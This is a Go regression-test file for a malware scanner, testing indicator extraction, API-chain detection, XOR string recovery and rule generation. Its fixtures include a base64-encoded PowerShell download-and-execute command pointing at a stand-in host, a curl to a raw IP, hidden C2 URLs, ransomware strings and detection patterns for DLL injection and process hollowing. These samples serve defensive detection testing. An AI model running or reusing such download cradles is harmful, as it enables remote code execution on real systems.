package main

import (
	"bytes"
	"crypto/md5"
	"debug/pe"
	"encoding/base64"
	"encoding/binary"
	"fmt"
	"os"
	"path/filepath"
	"slices"
	"strings"
	"testing"
	"unicode/utf16"
)

// Regression tests for the December 2026 audit (Docs/audit-2026-12.md). Each
// test names the finding it pins. All samples are inert text built here.

func scanBytes(t *testing.T, name string, data []byte, mode string) ScanResult {
	t.Helper()
	path := filepath.Join(t.TempDir(), name)
	if err := os.WriteFile(path, data, 0o600); err != nil {
		t.Fatal(err)
	}
	cfg, err := parseFlags([]string{"-m", mode, "-f", path})
	if err != nil {
		t.Fatal(err)
	}
	result, err := ScanFile(cfg, NewProgress(false, nil))
	if err != nil {
		t.Fatal(err)
	}
	return result
}

func utf16LE(text string) []byte {
	var out []byte
	for _, unit := range utf16.Encode([]rune(text)) {
		out = append(out, byte(unit), byte(unit>>8))
	}
	return out
}

func xorBytes(data []byte, key byte) []byte {
	out := make([]byte, len(data))
	for i := range data {
		out[i] = data[i] ^ key
	}
	return out
}

// F-01: appending indicator phrases must not turn an executable into a
// "security tool", while a text catalogue keeps the low cap.
func TestAuditVerdictCannotBeTalkedDown(t *testing.T) {
	catalog := buildResearchArtifactCorpus()
	score := func(fileType string) ScanResult {
		result := ScanResult{FileType: fileType}
		for i := range 5 {
			AddFinding(&result, "Critical", "Test", fmt.Sprintf("finding %d", i), "x", 30, 0)
		}
		AssessResearchArtifact(&result, catalog)
		FinalizeRisk(&result)
		return result
	}
	for _, executable := range []string{"PE executable", "ELF binary", "PowerShell script", "unknown binary", "ZIP container"} {
		got := score(executable)
		if got.RiskScore != contradictedScoreCap || strings.Contains(got.Verdict, "likely security tool") {
			t.Errorf("%s: score %d verdict %q, want %d without a benign claim", executable, got.RiskScore, got.Verdict, contradictedScoreCap)
		}
	}
	if got := score("text"); got.RiskScore != researchArtifactScoreCap {
		t.Errorf("text catalogue scored %d, want %d", got.RiskScore, researchArtifactScoreCap)
	}
}

// F-02: chains need the APIs that implement them.
func TestAuditChainsRequireSpecificAPIs(t *testing.T) {
	run := func(names ...string) []string {
		result := &ScanResult{}
		for _, name := range names {
			result.Functions = append(result.Functions, FunctionHit{Name: name, Family: "process injection"})
		}
		DetectAPIChains(result)
		var titles []string
		for _, f := range result.Findings {
			titles = append(titles, f.Title)
		}
		return titles
	}
	if got := run("OpenProcess", "CreateProcess", "ResumeThread", "SetWindowsHookEx", "QueueUserAPC", "WSAStartup", "LoadLibrary", "WriteFile"); len(got) != 0 {
		t.Errorf("ordinary runtime APIs produced chains: %v", got)
	}
	if got := run("OpenProcess", "VirtualAllocEx", "WriteProcessMemory", "CreateRemoteThread", "LoadLibrary"); !slices.Contains(got, "Classic DLL injection chain") {
		t.Errorf("DLL injection not detected: %v", got)
	}
	if got := run("CreateProcess", "WriteProcessMemory", "SetThreadContext", "ResumeThread"); !slices.Contains(got, "Process hollowing chain") {
		t.Errorf("process hollowing not detected: %v", got)
	}
}

// The chain table is matched by name against apiPatterns; a typo would make a
// chain silently unreachable.
func TestAuditChainAPIsExist(t *testing.T) {
	known := map[string]bool{"GetAsyncKeyState": true, "(credential access)": true}
	for _, pattern := range apiPatterns {
		known[pattern.Name] = true
	}
	for _, chain := range apiChains {
		for _, group := range chain.Requires {
			for _, name := range group {
				if !known[name] {
					t.Errorf("%s: %q is not an API the scanner reports", chain.ID, name)
				}
			}
		}
	}
}

// F-03: PowerShell -EncodedCommand is base64 of UTF-16LE.
func TestAuditDecodesEncodedCommand(t *testing.T) {
	command := "IEX (New-Object Net.WebClient).DownloadString('http://stage-two.xyz/a.ps1')"
	line := "powershell.exe -nop -enc " + base64.StdEncoding.EncodeToString(utf16LE(command))
	for _, name := range []string{"run.ps1", "blob.bin"} {
		data := []byte(line)
		if name == "blob.bin" {
			data = append(append(bytes.Repeat([]byte{0, 1, 2, 0xff}, 64), data...), 0)
		}
		got := scanBytes(t, name, data, "standard")
		if !slices.Contains(got.IOCs.URLs, "http://stage-two.xyz/a.ps1") {
			t.Errorf("%s: URLs = %v", name, got.IOCs.URLs)
		}
	}
	if _, ok := decodeUTF16LEText([]byte("plain ascii text is not utf-16")); ok {
		t.Error("ASCII text was taken for UTF-16LE")
	}
}

// F-04, F-05: triage keeps every indicator type.
func TestAuditTriageKeepsAllTypes(t *testing.T) {
	got := scanBytes(t, "ioc.txt", []byte(`Global\OnlyOneInstance_77
\\.\pipe\update_channel_9
1BoatSLRHtKNngkdXEeobR76b53LETtpyT
bc1qar0srrr7xfkvy5l643lydnw9re59gtzzwf5mdq
`), "standard").IOCs
	if len(got.Mutexes) != 1 || len(got.NamedPipes) != 1 || len(got.CryptoWallets) != 2 {
		t.Errorf("mutexes=%v pipes=%v wallets=%v", got.Mutexes, got.NamedPipes, got.CryptoWallets)
	}
}

func TestAuditWalletChecksums(t *testing.T) {
	for value, want := range map[string]bool{
		"1BoatSLRHtKNngkdXEeobR76b53LETtpyT":                             true,
		"1BoatSLRHtKNngkdXEeobR76b53LETtpyU":                             false,
		"3J98t1WpEZ73CNmQviecrnyiWrnqRhWNLy":                             true,
		"bc1qar0srrr7xfkvy5l643lydnw9re59gtzzwf5mdq":                     true,
		"bc1qar0srrr7xfkvy5l643lydnw9re59gtzzwf5mdp":                     false,
		"bc1p0xlxvlhemja6c4dqv22uapctqupfhlxm9h8z3k2e72q4k9hcz7vqzk5jj0": true,
	} {
		if got := normalizeBitcoinAddress(value) != ""; got != want {
			t.Errorf("%s valid=%v, want %v", value, got, want)
		}
	}
}

// F-06: source paths are not mining pools.
func TestAuditPoolPathIsNotMining(t *testing.T) {
	run := func(corpus string) bool {
		result := &ScanResult{}
		AnalyzePatternsWithCorpus(result, nil, Config{}, corpus)
		return hasFindingTitle(result.Findings, "Mining pool connection strings")
	}
	if run("/usr/lib/go/src/sync/pool.go mempool.go threadpool.rs") {
		t.Error("pool source paths reported as mining")
	}
	for _, corpus := range []string{"stratum+tcp://x:3333", "gulf.moneroocean.stream:10128", "xmrig"} {
		if !run(corpus) {
			t.Errorf("%q no longer detected", corpus)
		}
	}
}

// F-07: reversed text yields hidden URLs, never mirrored addresses.
func TestAuditReversedTextIOCs(t *testing.T) {
	got := scanBytes(t, "a.sh", []byte("#!/bin/sh\ncurl http://45.66.77.88/x\nping ti.vendor.com\n# "+reverseString("http://hidden-drop.xyz/p.exe")+"\n"), "standard").IOCs
	if !slices.Contains(got.URLs, "http://hidden-drop.xyz/p.exe") {
		t.Errorf("reversed URL not recovered: %v", got.URLs)
	}
	if slices.Contains(got.IPv4, "88.77.66.45") || slices.Contains(got.IPv4, "88.77.66.54") || slices.Contains(got.Domains, "moc.rodnev.it") {
		t.Errorf("mirrored indicators reported: %v %v", got.IPv4, got.Domains)
	}
}

// F-09: a flood of ASCII strings must not hide UTF-16 ones.
func TestAuditWideStringsSurviveASCIIFlood(t *testing.T) {
	var data []byte
	for i := range 400 {
		data = append(data, fmt.Sprintf("filler-%05d\x00", i)...)
	}
	data = append(data, utf16LE("wide-marker-string")...)
	extracted, _, truncated := ExtractStrings(data, 5, 100)
	if !truncated || len(extracted) > 100 {
		t.Fatalf("got %d strings, truncated=%v", len(extracted), truncated)
	}
	if !slices.ContainsFunc(extracted, func(s ExtractedString) bool {
		return s.Encoding == "utf16le" && strings.HasSuffix(s.Value, "wide-marker-string")
	}) {
		t.Error("UTF-16 string was dropped")
	}
}

// F-10: case-sensitive configuration values keep their case.
func TestAuditConfigKeepsCase(t *testing.T) {
	got := scanBytes(t, "cfg.txt", []byte("https://api.telegram.org/bot1234567890:AAbbCCddEEffGGhhIIjjKKllMMnnOOppQQr/sendMessage\ncampaign_id=AbCdEf01\n"), "standard").MalwareConfig
	if got == nil || !slices.Contains(got.BotTokens, "bot1234567890:AAbbCCddEEffGGhhIIjjKKllMMnnOOppQQr") || !slices.Contains(got.CampaignID, "AbCdEf01") {
		t.Errorf("config = %+v", got)
	}
}

// F-11: only real CA endpoints are treated as revocation infrastructure.
func TestAuditRevocationAllowlist(t *testing.T) {
	for host, want := range map[string]bool{
		"crl3.digicert.com": true, "ocsp.sectigo.com": true, "crl.microsoft.com": true,
		"crlupdate.evil-domain.xyz": false, "ocsp-login.badhost.ru": false, "crl.digicert.com.evil.xyz": false,
	} {
		if got := isRevocationHost(host); got != want {
			t.Errorf("isRevocationHost(%q) = %v, want %v", host, got, want)
		}
	}
}

func TestAuditIPv6Forms(t *testing.T) {
	got := ExtractIOCs("a 2001:db8::1 b 2001:db8:85a3::8a2e:370:7334 std::vec::Vec abc::def 12:34:56 00:1a:2b:3c:4d:5e").IPv6
	if want := []string{"2001:db8::1", "2001:db8:85a3::8a2e:370:7334"}; !slices.Equal(got, want) {
		t.Errorf("IPv6 = %v, want %v", got, want)
	}
}

// F-12: single-byte-XOR strings inside an otherwise normal file.
func TestAuditXORStrings(t *testing.T) {
	const key = 0x5a
	hidden := "https://buried-c2.xyz/panel/gate.php"
	data := append(bytes.Repeat([]byte{0x90, 0x00, 0x13}, 700), xorBytes([]byte("\x00\x00"+hidden+"\x00\x00"), key)...)
	data = append(data, bytes.Repeat([]byte{0}, 64)...)
	got := findXORStrings(data)
	if len(got) != 1 || got[0].Key != key || !strings.Contains(got[0].Value, hidden) {
		t.Fatalf("findXORStrings = %+v", got)
	}
	if result := scanBytes(t, "x.bin", data, "standard"); !slices.Contains(result.IOCs.URLs, hidden) {
		t.Errorf("URLs = %v", result.IOCs.URLs)
	}
	if plain := findXORStrings([]byte("see " + hidden + " in clear text")); len(plain) != 0 {
		t.Errorf("clear text reported as XOR: %+v", plain)
	}
}

// F-13: one observation contributes to the score once.
func TestAuditScoreGroups(t *testing.T) {
	result := &ScanResult{}
	AddFinding(result, "High", "Behavior", "Process injection API chain", "a", 24, 0)
	AddFinding(result, "High", "Capability", "Capability: Process injection", "b", 20, 0)
	AddFinding(result, "High", "Network", "Something unrelated", "c", 10, 0)
	FinalizeRisk(result)
	if result.RiskScore != 34 {
		t.Errorf("score = %d, want 24+10", result.RiskScore)
	}
	total := 0
	for _, points := range result.ScoreBreakdown {
		total += points
	}
	if total != result.RiskScore {
		t.Errorf("breakdown sums to %d, score is %d", total, result.RiskScore)
	}
	if len(result.Findings) != 3 {
		t.Error("superseded findings must stay in the report")
	}
}

// F-14: carving needs more than a magic number.
func TestAuditCarveValidation(t *testing.T) {
	if validCarveAt([]byte("\x7fELF magic in a parser table"), 0, "ELF binary") {
		t.Error("bare ELF magic accepted")
	}
	if !validCarveAt([]byte("\x7fELF\x02\x01\x01\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00"), 0, "ELF binary") {
		t.Error("ELF header rejected")
	}
	if validCarveAt([]byte{0x1f, 0x8b, 0x41, 0xff, 1, 2, 3, 4, 5, 6, 7}, 0, "Gzip compressed data") {
		t.Error("random gzip magic accepted")
	}
}

// F-15: rule-pack mistakes are reported.
func TestAuditRuleValidation(t *testing.T) {
	warnings := strings.Join(validateRules([]flatRule{
		{ID: "ok", Severity: "High", Score: 5, StringsAny: []string{"x"}},
		{ID: "ok", Severity: "Severe", Score: 500, RegexAny: []string{"("}},
		{Name: "empty"},
	}), "\n")
	for _, want := range []string{"duplicate id", "unknown severity", "outside 0-100", "does not compile", "missing id", "can never fire"} {
		if !strings.Contains(warnings, want) {
			t.Errorf("missing warning %q in:\n%s", want, warnings)
		}
	}
	if got := validateRules([]flatRule{{ID: "ok", Severity: "High", Score: 5, StringsAny: []string{"x"}}}); len(got) != 0 {
		t.Errorf("valid rule produced warnings: %v", got)
	}
}

// Expected values were computed independently with Python's uuid.uuid5 over the
// canonical JSON {"value":"..."} in the STIX 2.1 namespace. The literal IDs in
// the specification's own examples do not follow from that rule.
func TestAuditSTIXDeterministicIDs(t *testing.T) {
	for _, tt := range []struct{ kind, value, want string }{
		{"ipv4-addr", "198.51.100.3", "ipv4-addr--28bb3599-77cd-5a82-a950-b5bc3caf07c4"},
		{"domain-name", "example.com", "domain-name--bedb4899-d24b-5401-bc86-8f6b4cc18ec7"},
		{"url", "https://example.com/research/index.html", "url--47c3cf9a-5027-5bf0-997a-017c7edc7c55"},
	} {
		if got := stixSCOID(tt.kind, map[string]any{"value": tt.value}); got != tt.want {
			t.Errorf("%s: %s, want %s", tt.value, got, tt.want)
		}
	}
}

// F-16: exported rules must not match on shared platforms or generic atoms.
func TestAuditGeneratedRulesAreSpecific(t *testing.T) {
	result := ScanResult{
		FileName: "a.exe", FileType: "PE executable", Size: 4096, RiskScore: 90,
		Hashes:            Hashes{SHA256: strings.Repeat("ab", 32)},
		IOCs:              IOCSet{Domains: []string{"discord.com", "bad-c2.xyz"}, WindowsPaths: []string{`C:\Windows\System32\cmd.exe`}},
		SuspiciousStrings: []string{"CreateProcessW"},
	}
	yara := RenderYARARule(result)
	if strings.Contains(yara, "discord.com") || strings.Contains(yara, "any of ($path*)") || !strings.Contains(yara, "hash.sha256(0, filesize)") {
		t.Errorf("unexpected YARA rule:\n%s", yara)
	}
	sigma := RenderSigmaRule(result)
	if strings.Contains(sigma, "CreateProcessW") || strings.Contains(sigma, "discord.com") || !strings.Contains(sigma, "category: dns_query") || !strings.Contains(sigma, "product: windows") {
		t.Errorf("unexpected Sigma rule:\n%s", sigma)
	}
}

// The token scanners replaced expressions; they must accept the same tokens.
func TestAuditCandidateScanners(t *testing.T) {
	text := "x QUJDREVGR0hJSktMTU5PUA== y abc-DEF_ghi-JKL_mno-PQR z short"
	if got := base64Candidates(text); !slices.Equal(got, []string{"QUJDREVGR0hJSktMTU5PUA==", "abc-DEF_ghi-JKL_mno-PQR"}) {
		t.Errorf("base64Candidates = %q", got)
	}
	for _, value := range []string{"41-42-43-44-45-46-47-48-49", "41,42,43,44,45,46,47,48,49", "41:42", "plain"} {
		if got, want := mayHoldDelimitedHex(value), delimitedHexRe.MatchString(value); want && !got {
			t.Errorf("prefilter rejects %q", value)
		}
	}
}

func FuzzXORStrings(f *testing.F) {
	f.Add([]byte("\x00\x00http://a.b/c"), byte(7))
	f.Add(utf16LE("https://wide.example/x"), byte(0x41))
	f.Fuzz(func(t *testing.T, data []byte, key byte) {
		for _, item := range findXORStrings(xorBytes(data, key)) {
			if item.Key == 0 || item.Offset < 0 || item.Offset >= len(data) {
				t.Fatalf("invalid match %+v for %d bytes", item, len(data))
			}
		}
	})
}

func FuzzPEImphash(f *testing.F) {
	f.Add(minimalValidPE())
	f.Fuzz(func(t *testing.T, data []byte) {
		result := &ScanResult{}
		_ = analyzePE(result, Config{}, data, bytes.NewReader(data))
		if result.PE != nil && result.PE.Imphash != "" && len(result.PE.Imphash) != 32 {
			t.Fatalf("imphash %q", result.PE.Imphash)
		}
	})
}

func BenchmarkExtractIOCsText(b *testing.B) {
	line := "2026-01-02 10:11:12 INFO worker request path=/api/v1/items id=abcdef0123456789 host=node-17.internal.example.com ok\n"
	text := strings.Repeat(line, 1<<20/len(line))
	b.SetBytes(int64(len(text)))
	for b.Loop() {
		ExtractIOCs(text)
	}
}

// The copy button must not rebuild the value from a JavaScript literal.
func TestAuditHTMLCopyUsesPageText(t *testing.T) {
	path := filepath.Join(t.TempDir(), "r.html")
	if err := WriteHTMLReport(path, ScanResult{IOCs: IOCSet{WindowsPaths: []string{`C:\Users\new\x'y.exe`}}}); err != nil {
		t.Fatal(err)
	}
	data, err := os.ReadFile(path)
	if err != nil {
		t.Fatal(err)
	}
	if strings.Contains(string(data), "copyIOC(this,") {
		t.Error("IOC value is embedded in an inline script")
	}
}

func TestAuditVendorURLsAreContext(t *testing.T) {
	for value, want := range map[string]string{
		"https://learn.microsoft.com/powershell":        iocCatBenignInfra,
		"https://github.com/user/repo/releases/x.exe":   iocCatActionable,
		"https://learn.microsoft.com.evil.xyz/gate.php": iocCatActionable,
	} {
		if got := classifyIOCValue("url", value).Category; got != want {
			t.Errorf("%s: %s, want %s", value, got, want)
		}
	}
}

// Disk and VM tools open a physical drive too; the High finding also needs
// device control and a destructive file operation.
func TestAuditRawDiskSeverity(t *testing.T) {
	severity := func(corpus string) string {
		result := &ScanResult{}
		AnalyzePatternsWithCorpus(result, nil, Config{}, corpus)
		for _, f := range result.Findings {
			if f.Technique == "Disk Wipe (T1561)" || f.Technique == "Data Destruction (T1485)" {
				return f.Severity
			}
		}
		return ""
	}
	for corpus, want := range map[string]string{
		`\\.\physicaldrive0 deviceiocontrol setendoffile`: "High",
		`\\.\physicaldrive0 writefile`:                    "Medium",
		"deviceiocontrol setendoffile":                    "",
	} {
		if got := severity(corpus); got != want {
			t.Errorf("%q: %q, want %q", corpus, got, want)
		}
	}
}

// An address in an ordinary program is not command and control.
func TestAuditC2NeedsCorroboration(t *testing.T) {
	benign := scanBytes(t, "notes.txt", []byte("Docs at https://project.somehost.xyz/guide and version 1.0.0.0\n"), "standard")
	if c := benign.MalwareConfig; c == nil || len(c.C2) != 0 || !slices.Contains(c.NetworkObservables, "https://project.somehost.xyz/guide") || slices.Contains(c.NetworkObservables, "1.0.0.0") {
		t.Errorf("benign config = %+v", c)
	}
	if hasFindingTitle(benign.Findings, "Malware configuration recovered") {
		t.Error("benign file reported a recovered malware configuration")
	}
	result := &ScanResult{IOCs: IOCSet{URLs: []string{"http://bad-c2.xyz/gate.php"}}}
	AddFinding(result, "High", "Behavior", "Process injection API chain", "x", 24, 0)
	ExtractMalwareConfig(result, "")
	if result.MalwareConfig == nil || !slices.Contains(result.MalwareConfig.C2, "http://bad-c2.xyz/gate.php") {
		t.Errorf("corroborated config = %+v", result.MalwareConfig)
	}
}

// Tightening the ransomware strings must not lose samples whose note is encrypted.
func TestAuditRansomwareStrings(t *testing.T) {
	run := func(corpus string, wallets ...string) bool {
		result := &ScanResult{IOCs: IOCSet{CryptoWallets: wallets}}
		AnalyzePatternsWithCorpus(result, nil, Config{}, corpus)
		return hasFindingTitle(result.Findings, "Ransomware-style strings")
	}
	if !run("cryptgenkey cryptencrypt tasksche.exe", "13AM4VW2dhxYgXeQepoHkHSQuy6NgaEb94") ||
		!run("gx7ekbenv2riucmf.onion cryptimportkey") || !run("your files have been encrypted, buy the decryptor") {
		t.Error("ransomware signal lost")
	}
	if run("bitcoin core wallet: encrypt your wallet with a passphrase") || run("tor browser resolves .onion names over encrypted circuits") {
		t.Error("ordinary wallet or browser text reported as ransomware")
	}
}

func TestAuditDomainArtifacts(t *testing.T) {
	got := ExtractIOCs(".data.rel.ro http://ocsp.digicert.com0A http://drop.evil.ro/x")
	slices.Sort(got.Domains)
	if !slices.Equal(got.Domains, []string{"drop.evil.ro", "ocsp.digicert.com"}) {
		t.Errorf("domains = %v", got.Domains)
	}
	if !slices.Contains(got.URLs, "http://ocsp.digicert.com") {
		t.Errorf("urls = %v", got.URLs)
	}
}

// F-05: the import hash keeps import-table order and the reference naming
// rules (extension dropped, lower case, ordinals as "ordN").
func TestAuditImphashValue(t *testing.T) {
	build := func(library string) (*pe.File, []byte) {
		data := make([]byte, 0x400)
		le := binary.LittleEndian
		desc := func(at int, thunk, name uint32) {
			le.PutUint32(data[at:], thunk)
			le.PutUint32(data[at+12:], name)
			le.PutUint32(data[at+16:], thunk)
		}
		desc(0x100, 0x200, 0x300)
		desc(0x114, 0x240, 0x310)
		copy(data[0x300:], "USER32.dll")
		copy(data[0x310:], library)
		copy(data[0x342:], "MessageBoxA")
		copy(data[0x362:], "CreateFileW")
		le.PutUint64(data[0x200:], 0x340)
		le.PutUint64(data[0x240:], 0x360)
		le.PutUint64(data[0x248:], 1<<63|7)
		header := &pe.OptionalHeader64{NumberOfRvaAndSizes: 16}
		header.DataDirectory[pe.IMAGE_DIRECTORY_ENTRY_IMPORT] = pe.DataDirectory{VirtualAddress: 0x100, Size: 60}
		section := &pe.Section{SectionHeader: pe.SectionHeader{VirtualSize: 0x400, Size: 0x400}}
		return &pe.File{OptionalHeader: header, Sections: []*pe.Section{section}}, data
	}
	want := fmt.Sprintf("%x", md5.Sum([]byte("user32.messageboxa,kernel32.createfilew,kernel32.ord7")))
	if got := peImphash(build("KERNEL32.dll")); got != want {
		t.Errorf("imphash = %q, want %q", got, want)
	}
	// The reference tools translate these ordinals to names; no value is better than a wrong one.
	if got := peImphash(build("WS2_32.dll")); got != "" {
		t.Errorf("ws2_32 ordinal import produced %q", got)
	}
}

// Independent structural signs of packing add up; several entropy readings do not.
func TestAuditPackedStructure(t *testing.T) {
	score := func(titles ...string) (int, *ScanResult) {
		result := &ScanResult{PE: &PEInfo{}}
		for _, title := range titles {
			AddFinding(result, "Low", "PE", title, title, 4, 0)
		}
		AssessPEStructure(result)
		for _, f := range result.Findings {
			if f.Title == packedStructureTitle {
				return f.Score, result
			}
		}
		return 0, result
	}
	if got, _ := score("Very high file entropy", "High-entropy PE section"); got != 6 {
		t.Errorf("entropy alone scored %d, want 6", got)
	}
	if got, _ := score("High-entropy PE section", "Writable and executable PE section", "PE entry point in writable section", "Direct PEB access"); got != 36 {
		t.Errorf("packed loader scored %d, want 36", got)
	}
	got, result := score("High IOC density", "Direct PEB access")
	if got != 0 || result.Findings[0].Score != 0 || result.Findings[0].Severity != "Info" {
		t.Errorf("weak PE evidence still scored: %d %+v", got, result.Findings[0])
	}
}
